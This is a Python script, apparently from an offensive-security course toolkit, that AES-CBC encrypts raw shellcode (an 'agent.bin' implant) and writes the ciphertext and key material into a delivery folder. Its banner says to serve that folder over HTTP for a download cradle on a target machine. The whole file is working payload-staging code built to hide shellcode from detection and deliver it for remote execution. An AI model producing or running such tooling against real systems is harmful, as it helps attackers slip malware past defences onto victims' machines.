#!/usr/bin/env python3
"""
╔══════════════════════════════════════════════════════════════════════════════╗
║     PREPARE HTTP DELIVERY — Converts encoder output for download cradle      ║
╠══════════════════════════════════════════════════════════════════════════════╣
║  Takes output from aes_encoder.py -s and creates files the cradle expects   ║
║                                                                              ║
║  USAGE:                                                                      ║
║    Step 1: python3 aes_encoder.py agent.bin -p "P@ss" -s                     ║
║    Step 2: python3 prepare_delivery.py agent.bin.aes                         ║
║    Step 3: cd delivery/ && python3 -m http.server 80                         ║
║                                                                              ║
║  Or all-in-one:                                                              ║
║    python3 prepare_delivery.py agent.bin -p "MyP@ss"                         ║
║    (this runs the encoder for you, then prepares delivery files)             ║
╚══════════════════════════════════════════════════════════════════════════════╝
"""

import sys
import os
import secrets
import struct

# Try to import the encoder directly
try:
    sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))
    from aes_encoder import AES, pbkdf2_sha256, pkcs7_pad
    HAS_ENCODER = True
except ImportError:
    HAS_ENCODER = False

DELIVERY_DIR = "delivery"

def prepare_from_raw_shellcode(shellcode_path, password, iterations=100000):
    """Encrypt raw shellcode and create delivery files in one step."""
    
    with open(shellcode_path, 'rb') as f:
        shellcode = f.read()
    
    print(f"[*] Raw shellcode: {len(shellcode)} bytes")
    
    # Generate random salt and IV
    salt = secrets.token_bytes(16)
    iv = secrets.token_bytes(16)
    
    # Derive key with PBKDF2
    key = pbkdf2_sha256(password.encode(), salt, iterations, 32)
    
    # Pad and encrypt
    padded = pkcs7_pad(shellcode, 16)
    aes = AES(key)
    
    # CBC encrypt
    encrypted = b''
    prev_block = iv
    for i in range(0, len(padded), 16):
        block = padded[i:i+16]
        xored = bytes(a ^ b for a, b in zip(block, prev_block))
        enc_block = aes.encrypt_block(xored)
        encrypted += enc_block
        prev_block = enc_block
    
    print(f"[+] Encrypted: {len(encrypted)} bytes")
    
    # Create delivery directory
    os.makedirs(DELIVERY_DIR, exist_ok=True)
    
    # Save encrypted.bin (just the ciphertext, no salt/iv prepended)
    enc_path = os.path.join(DELIVERY_DIR, "encrypted.bin")
    with open(enc_path, 'wb') as f:
        f.write(encrypted)
    print(f"[+] Saved: {enc_path}")
    
    # Save keydata.txt (format: password|iterations|salt_hex|iv_hex)
    key_path = os.path.join(DELIVERY_DIR, "keydata.txt")
    with open(key_path, 'w') as f:
        f.write(f"{password}|{iterations}|{salt.hex()}|{iv.hex()}")
    print(f"[+] Saved: {key_path}")
    
    print(f"\n[*] Delivery files ready in ./{DELIVERY_DIR}/")
    print(f"[*] Start HTTP server: cd {DELIVERY_DIR} && python3 -m http.server 80")
    
    return salt, iv, encrypted

def prepare_from_encoder_output(base_path):
    """Read existing encoder output files and create delivery files."""
    
    enc_file = base_path + ".enc"
    meta_file = base_path + ".meta"
    
    if not os.path.exists(enc_file):
        print(f"[-] Not found: {enc_file}")
        print(f"[-] Run: python3 aes_encoder.py agent.bin -p 'password' -s")
        sys.exit(1)
    
    # Read encrypted file (format: salt(16) + iv(16) + ciphertext)
    with open(enc_file, 'rb') as f:
        data = f.read()
    
    salt = data[:16]
    iv = data[16:32]
    encrypted = data[32:]
    
    # Read metadata
    meta = {}
    if os.path.exists(meta_file):
        with open(meta_file, 'r') as f:
            for line in f:
                k, v = line.strip().split('=', 1)
                meta[k] = v
    
    password = meta.get('password', 'OSEPPassword2024!')
    iterations = meta.get('iterations', '100000')
    
    print(f"[*] Password: {password}")
    print(f"[*] Iterations: {iterations}")
    print(f"[*] Salt: {salt.hex()}")
    print(f"[*] IV: {iv.hex()}")
    print(f"[*] Ciphertext: {len(encrypted)} bytes")
    
    # Create delivery directory
    os.makedirs(DELIVERY_DIR, exist_ok=True)
    
    # Save encrypted.bin
    enc_path = os.path.join(DELIVERY_DIR, "encrypted.bin")
    with open(enc_path, 'wb') as f:
        f.write(encrypted)
    print(f"[+] Saved: {enc_path}")
    
    # Save keydata.txt
    key_path = os.path.join(DELIVERY_DIR, "keydata.txt")
    with open(key_path, 'w') as f:
        f.write(f"{password}|{iterations}|{salt.hex()}|{iv.hex()}")
    print(f"[+] Saved: {key_path}")
    
    print(f"\n[*] Delivery files ready in ./{DELIVERY_DIR}/")
    print(f"[*] Start HTTP server: cd {DELIVERY_DIR} && python3 -m http.server 80")

def main():
    if len(sys.argv) < 2:
        print("Usage:")
        print("  python3 prepare_delivery.py agent.bin -p 'password'   (encrypt + prepare)")
        print("  python3 prepare_delivery.py agent.bin.aes             (from encoder -s output)")
        sys.exit(1)
    
    path = sys.argv[1]
    
    # Check if this is raw shellcode (encrypt from scratch)
    if path.endswith('.bin') and '-p' in sys.argv:
        password_idx = sys.argv.index('-p') + 1
        password = sys.argv[password_idx]
        iterations = 100000
        if '-i' in sys.argv:
            iterations = int(sys.argv[sys.argv.index('-i') + 1])
        
        if HAS_ENCODER:
            prepare_from_raw_shellcode(path, password, iterations)
        else:
            print("[-] Cannot import aes_encoder.py — run encoder first with -s flag")
            print(f"    python3 aes_encoder.py {path} -p '{password}' -s")
            print(f"    python3 prepare_delivery.py {path}.aes")
            sys.exit(1)
    
    # Otherwise, read existing encoder output
    elif path.endswith('.aes'):
        prepare_from_encoder_output(path)
    else:
        # Try treating it as encoder output prefix
        if os.path.exists(path + ".enc"):
            prepare_from_encoder_output(path)
        else:
            print(f"[-] Unrecognized input: {path}")
            print("[-] Provide either raw .bin or encoder .aes prefix")
            sys.exit(1)

if __name__ == "__main__":
    main()
